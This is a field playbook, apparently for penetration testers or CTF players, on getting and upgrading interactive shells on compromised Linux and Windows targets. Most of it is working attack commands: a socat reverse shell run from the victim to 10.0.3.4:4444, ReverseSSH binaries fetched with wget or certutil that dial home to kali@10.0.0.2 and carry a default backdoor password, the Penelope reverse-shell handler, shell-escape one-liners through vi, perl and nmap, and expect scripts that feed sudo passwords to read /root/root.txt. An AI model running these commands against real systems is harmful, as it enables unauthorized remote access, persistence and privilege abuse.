# Full TTY Field Playbook

## Preconditions: `/etc/shells` Membership

**When to use:** A program on the target rejects your `SHELL` variable with `The value for the SHELL variable was not found in the /etc/shells file` (e.g. `pkexec`), or you need a login shell path that `chsh`/`getusershell` will accept.

**Key fact:** `/etc/shells` is consulted by *some* programs only. It is **not** a prerequisite for allocating a PTY — skip this section if you only need a pseudo-terminal.

Actions:

1. Confirm the shell you intend to advertise exists as an absolute path on the target.
2. Check whether that exact path is already listed:

```bash
cat /etc/shells
```

3. If the exact path is missing (e.g. `/bin/bash` absent but `/bin/sh` present), append it as root:

```bash
printf '/bin/bash\n' >> /etc/shells
```

4. Re-check:

```bash
grep -Fx '/bin/bash' /etc/shells
```

5. Export the same absolute path in the session before invoking the rejecting program:

```bash
export SHELL=/bin/bash
```

Preconditions: root (or write access to `/etc/shells`); the target path must match the real binary byte-for-byte.

---

## PTY Allocation with Python `pty.spawn`

**When to use:** You have command execution but no interactive TTY; you need job control, `readline`, `sudo` prompts, or full-screen programs to work.

**Preconditions:** Python 3 present on the target.

Actions:

1. Spawn the shell attached to the current stdin/stdout/stderr, which gives the shell a pseudo-terminal in this session:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Verify you are on a PTY (expect a `/dev/pts/N` device, not `not a tty`):

```bash
tty
```

3. Read the current terminal dimensions and settings (`-a` prints all current settings; output is terminal-specific, so use the values reported by the current session):

```bash
stty -a
```

4. Record the `rows` and `columns` values for later use with `stty`/`resize`.

Notes: `pty.spawn` connects the child to *this* session's streams — it only helps if your current channel already carries a terminal.

---

## PTY Allocation with `script`

**When to use:** Python is unavailable; you want a PTY with a one-liner and a recorded (or discarded) typescript.

**Preconditions:** `util-linux` `script` binary present.

Actions:

1. Spawn Bash on a pseudo-terminal; `/dev/null` discards the typescript, `-q` suppresses start/completion messages, `-c` runs Bash instead of the default shell:

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
```

2. Confirm the PTY:

```bash
tty
```

3. To keep a transcript for later analysis, substitute a file path instead of `/dev/null`:

```bash
script -qc /bin/bash /path/to/transcript
```

---

## Terminal State Restoration After a Suspended Session

**When to use:** You spawned a Netcat session, it dropped to a half-dead state, or your shell has no terminal attributes (no echo, no prompt).

**Preconditions:** The shell is **Bash** — the `CTRL+Z` / `fg` recovery sequence uses Bash job control. If the current shell is not Bash, start Bash first (`/bin/bash` or `bash -i`); the sequence will not behave the same under `sh`, `dash`, `csh`, or a raw `nc` wrapper.

Actions:

1. Inside the `nc` session, suspend the job with `CTRL+Z`.
2. Restore the local terminal to raw mode with echo disabled and bring the job back:

```bash
stty raw -echo; fg;
```

3. Verify the session is alive:

```bash
ls
```

4. Set the remote shell and terminal environment, then apply the dimensions you captured earlier with `stty -a` (substitute your own values):

```bash
export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

5. Drop out cleanly: `CTRL+Z`, then `stty sane` and `fg`/`exit` as needed.

Notes: `TERM=screen` is a common safe default when the real terminal type is unknown or unsupported by the remote terminfo database.

---

## PTY via `socat`

**When to use:** You want the target to allocate its own PTY, or you need a listener that accepts a PTY-backed connection on a fixed port.

**Preconditions:** `socat` on both ends; outbound TCP from target to your listener address/port.

Actions — listener (your host), raw mode, local echo disabled, TCP listen on 4444:

```bash
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

Actions — victim command (run on the target), allocating a pty, joining stderr, creating a session, forwarding SIGINT, applying sane terminal settings:

```bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.0.3.4:4444
```

Variants:

| Need | Change |
|---|---|
| Child needs a controlling terminal | add `ctty` to the victim option list |
| Non-interactive shell | replace `bash -li` with `sh` |
| Raw remote shell, no PTY | drop `pty` (loses job control/readline) |
| Bind a specific local port | `tcp-listen:4444,reuseaddr,fork` |

Check that the listener is up before triggering the victim:

```bash
ss -lntp | grep 4444
```

---

## Shell Spawn Matrix (No PTY)

**When to use:** You have command execution but cannot spawn a PTY; you want an interactive-ish shell for one-liners, piping, or editors.

**Preconditions:** The interpreter/editor listed must exist on the target. Run one at a time; they are not cumulative.

| Technique | Command | Notes |
|---|---|---|
| Python | `python -c 'import pty; pty.spawn("/bin/sh")'` | Gives a real PTY (Python 2/3 depending on `python`) |
| Python (no PTY) | `echo os.system('/bin/bash')` | Runs via `os.system`; stdin not a terminal |
| Direct interactive | `/bin/sh -i` | `-i` forces interactive mode; may still lack a tty |
| `script` | `script -qc /bin/bash /dev/null` | Allocates a PTY; `script` must exist |
| Perl | `perl -e 'exec "/bin/sh";'` | `exec` replaces the process; no PTY |
| Perl (IRB) | `exec "/bin/sh"` | Typed at an existing Perl/IRB prompt |
| Ruby | `exec "/bin/sh"` | Typed at a Ruby/IRB prompt |
| Lua | `os.execute('/bin/sh')` | Typed at a Lua prompt |
| IRB | `exec "/bin/sh"` | Typed at an IRB prompt |
| vi | `:!bash` | Run from vi/vim normal mode |
| vi (force shell) | `:set shell=/bin/bash:shell` | Set the shell vi uses for `:!` |
| Nmap | `!sh` | **Version-specific:** only Nmap builds that still expose `--interactive`. Later releases removed `--interactive`, so `!sh` will not work there. |

Fallback if `/bin/sh` is missing or restricted: try `/bin/bash`, `/bin/dash`, `/bin/zsh`, `/bin/dash`, or `busybox sh`.

---

## Reverse SSH Server Drop (ReverseSSH)

**When to use:** You want interactive shell access plus `sftp`/`scp` file transfer and port forwarding over a single channel — a raw reverse shell cannot carry SFTP.

**Preconditions:** Statically-linked `ssh` server binary for the target architecture; outbound network from target to your listener; the binary must be executable (`chmod +x`). Windows variant requires **Windows 10 build 17763 or newer** for full interactive PowerShell.

### 1. Prepare the listener on your host

In listener mode, `-l` enables the listener and `-p 4444` selects the port on which it accepts the target's connection.

1. Drop the binary on your host via your preferred method (wget shown):

```bash
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh
```

2. Start the listener:

```bash
/dev/shm/reverse-ssh -v -l -p 4444
```

### 2a. Linux target

Transfer the same `upx_reverse-sshx86` artifact to `/dev/shm/reverse-ssh` and make it executable. The target's `-p 4444` selects the listener port above; `kali@10.0.0.2` supplies the account and host used to dial home.

```bash
/dev/shm/reverse-ssh -p 4444 kali@10.0.0.2
```

### 2b. Windows target

Full interactive PowerShell requires Windows 10 build 17763 or newer.

```bash
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe
```

```bash
reverse-ssh.exe -p 4444 kali@10.0.0.2
```

Notes on `certutil`: `-f -urlcache` forces a URL fetch; available parameters vary by version. If this form is unavailable on the target, check the local syntax with `certutil -?` and adapt (or use `curl`/`Invoke-WebRequest` if present).

### 3. Connect after the reverse channel is established

In reverse mode the listener binds port **8888** by default, or the value supplied with `-b`. Incoming connections accept **any username** with the default password `letmeinbrudipls`. The remote shell runs with the privileges of the account that launched `reverse-ssh(.exe)`.

```bash
ssh -p 8888 127.0.0.1
```

```bash
sftp -P 8888 127.0.0.1
```

Optional port forwarding over the same channel:

```bash
ssh -p 8888 -N -L 8080:127.0.0.1:80 127.0.0.1
```

Change the bound port from the target side if 8888 is taken:

```bash
/dev/shm/reverse-ssh -p 4444 -b 2222 kali@10.0.0.2
```

---

## Penelope Shell Handler

**When to use:** You want reverse shells automatically upgraded to PTY, want Unix-like terminal resizing, and want a log of shell interactions. For Windows shells it provides readline but **not** real-time terminal resizing.

**Preconditions:** `penelope` binary available on your listener host; inbound TCP to the target's reverse-shell callback port.

Actions:

1. Start the handler; it listens on `0.0.0.0:4444` by default:

```bash
./penelope
```

2. Have the target connect back to that port (any reverse shell payload works — it is upgraded in place).
3. Read the session log from the handler output/log file for post-session review.

---

## No TTY: Driving Interactive Prompts with `expect`

**When to use:** You cannot obtain a full TTY but must answer an interactive prompt (e.g. `sudo`) or drive a program that reads user input.

**Preconditions:** `expect` on your host; the target program must read the password from stdin (e.g. `sudo -S`). Use only in an authorized lab, and avoid placing real credentials in shell history or source files — pass them via environment variables or a file with restrictive permissions.

Actions:

1. Run `expect` to spawn the privileged command, wait for the password prompt, send the credential, and hand control back to you with `interact`:

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send " ";send "\r\n";interact'
```

2. Generalize the pattern to other prompts, substituting the real password value at runtime:

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "$ENV(SUDO_PASS)\r\n";interact'
```

3. Non-interactive variant — pipe the password straight in (no prompt matching needed):

```bash
echo 'PASSWORD' | sudo -S cat /root/root.txt
```

4. Capture output without entering the interactive loop:

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "$ENV(SUDO_PASS)\r\n";expect eof'
```

Prompt-pattern notes: `expect "*password*"` matches loosely — tighten it (e.g. `"\[sudo\] password for .*:"`) if the target prints unrelated lines containing the word "password". `send " "` in the reference pattern is a placeholder for the secret; `send "\r\n"` submits the line.
